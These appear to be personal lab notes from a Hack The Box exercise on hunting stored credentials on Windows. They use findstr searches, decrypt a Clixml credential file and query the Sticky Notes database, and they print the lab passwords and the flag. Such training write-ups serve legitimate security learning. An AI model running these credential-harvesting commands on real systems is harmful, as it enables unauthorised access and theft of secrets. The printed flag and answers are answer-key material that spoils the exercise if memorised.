Credentials can unlock many doors for us during our assessments. We may find credentials during our privilege escalation enumeration that can lead directly to local admin access, grant us a foothold into the Active Directory domain environment, or even be used to escalate privileges within the domain. There are many places that we may find credentials on a system, some more obvious than others.

## Application Configuration Files

#### Searching for Files

```bash
PS C:\htb> findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml
```

we find the password in
```bash
PS C:\users\public\Documents> type settings.xml
```

answer is
```bash
Pr0xyadm1nPassw0rd!
```

now we see the bob
```bash
PS C:\Users\bob>  $credential = Import-Clixml -Path 'C:\scripts\pass.xml'
PS C:\Users\bob> $credential.GetNetworkCredential().username
bob
PS C:\Users\bob>  $credential.GetNetworkCredential().password
Str0ng3ncryptedP@ss!
PS C:\Users\bob> dir

```

```bash
PS C:\Users\bob\Desktop> type flag.txt
3ncryt10n_w0nt_4llw@ys_s@v3_y0u
```


# Other Files

```bash

PS C:\htb> Set-ExecutionPolicy Bypass -Scope Process

Execution Policy Change
The execution policy helps protect you from scripts that you do not trust. Changing the execution policy might expose
you to the security risks described in the about_Execution_Policies help topic at
https:/go.microsoft.com/fwlink/?LinkID=135170. Do you want to change the execution policy?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "N"): A

PS C:\htb> cd .\PSSQLite\
PS C:\htb> Import-Module .\PSSQLite.psd1
PS C:\htb> $db = 'C:\Users\htb-student\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite'
PS C:\htb> Invoke-SqliteQuery -Database $db -Query "SELECT Text FROM Note" | ft -wrap
 
Text
----
\id=de368df0-6939-4579-8d38-0fda521c9bc4 vCenter
\id=e4adae4c-a40b-48b4-93a5-900247852f96
\id=1a44a631-6fff-4961-a4df-27898e9e1e65 root:Vc3nt3R_adm1n!
\id=c450fc5f-dc51-4412-b4ac-321fd41c522a Thycotic demo tomorrow at 10am
\id=e30f6663-29fa-465e-895c-b031e061a26a Network
\id=c73f29c3-64f8-4cfc-9421-f65c34b4c00e
\id=69b4fc18-ae09-4226-af90-175ff4092b79 bob_adm:1qazXSW@3edc!

```



